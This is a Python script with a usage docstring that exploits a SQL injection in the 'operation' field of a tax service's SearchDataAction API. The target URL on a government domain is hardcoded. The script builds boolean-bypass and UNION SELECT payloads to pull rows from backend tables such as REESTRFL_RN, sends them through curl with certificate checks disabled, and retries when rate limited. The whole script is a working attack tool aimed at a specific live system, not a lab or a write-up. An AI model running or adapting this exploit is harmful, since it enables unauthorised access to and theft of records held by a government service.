"""Client for the `operation` SQL injection in SearchDataAction.

Target: POST /api/grp-public/grp/dispatch/SearchDataAction  (ms-grp-public -> ms-grp-rest:9106)
`operation` is concatenated into the SQL that ms-grp-rest executes, in the slot
`<column> <operation> <bound value>`.  Because the value behind the slot is a bind,
an injected fragment has to end with an operator so that the trailing bind stays a
valid operand:

    operation = "= 'x' OR 1=1 OR '1' ="
    ->  ... WHERE <column> = 'x' OR 1=1 OR '1' = <bind>

The same trick works for a UNION: the injected tail becomes the WHERE clause of the
appended query.

Usage:
  python3 tools/grp/inject.py --op "= 'x' OR 1=1 OR '1' ="
  python3 tools/grp/inject.py --union 11 --expr "vunp" --from REESTRFL_RN
"""
import argparse
import json
import subprocess
import sys
import time

URL = "https://grp.nalog.gov.by/api/grp-public/grp/dispatch/SearchDataAction"


def post(body, tries=6, gap=2.5):
    raw_body = json.dumps(body, ensure_ascii=False)
    for _ in range(tries):
        p = subprocess.run(
            ["curl", "-sSk", "-m", "60", "-X", "POST", "-H", "Content-Type: application/json",
             "-d", raw_body, URL],
            capture_output=True,
        )
        raw = p.stdout
        if raw.startswith(b"Too many"):
            time.sleep(gap)
            continue
        try:
            return json.loads(raw), raw
        except Exception:
            return None, raw
    return None, b"rate limited"


def run(op, name="Владимир", unp="100235551", isduty=None, quiet=False):
    body = {"unp": unp, "name": name, "operation": op}
    if isduty is not None:
        body["isduty"] = isduty
    doc, raw = post(body)
    if doc is None:
        return {"status": "non-json", "raw": raw[:200].decode("utf-8", "replace")}

    status = doc.get("status")
    if status == 500:
        msg = str(doc.get("message", ""))
        return {"status": 500, "badSql": "bad SQL grammar" in msg,
                "inner_bytes": msg.split("(")[-1].split(" ")[0] if "(" in msg else None}
    if status == 400:
        return {"status": 400, "message": str(doc.get("message"))[:120]}

    rows = doc.get("payerSeeks") or []
    out = {"status": 200, "rows": len(rows), "message": str(doc.get("message"))[:80]}
    if rows and not quiet:
        out["first"] = rows[0]
        if len(rows) > 1:
            out["second"] = rows[1]
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--op", help="raw operation value")
    ap.add_argument("--union", type=int, metavar="NCOLS",
                    help="append UNION SELECT <ncols> literal columns")
    ap.add_argument("--expr", help="comma separated expressions for the union columns")
    ap.add_argument("--from", dest="from_", default="dual")
    ap.add_argument("--where", default="'1' =", help="tail that absorbs the trailing bind")
    ap.add_argument("--name", default="Владимир")
    ap.add_argument("--unp", default="100235551")
    args = ap.parse_args()

    if args.union:
        cols = args.expr.split(",") if args.expr else ["NULL"] * args.union
        if len(cols) != args.union:
            print(f"--union {args.union} needs {args.union} expressions, got {len(cols)}",
                  file=sys.stderr)
            return 2
        op = f"= 'x' UNION SELECT {', '.join(cols)} FROM {args.from_} WHERE {args.where}"
    elif args.op:
        op = args.op
    else:
        ap.error("give --op or --union")

    result = run(op, name=args.name, unp=args.unp)
    print(json.dumps(result, ensure_ascii=False, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
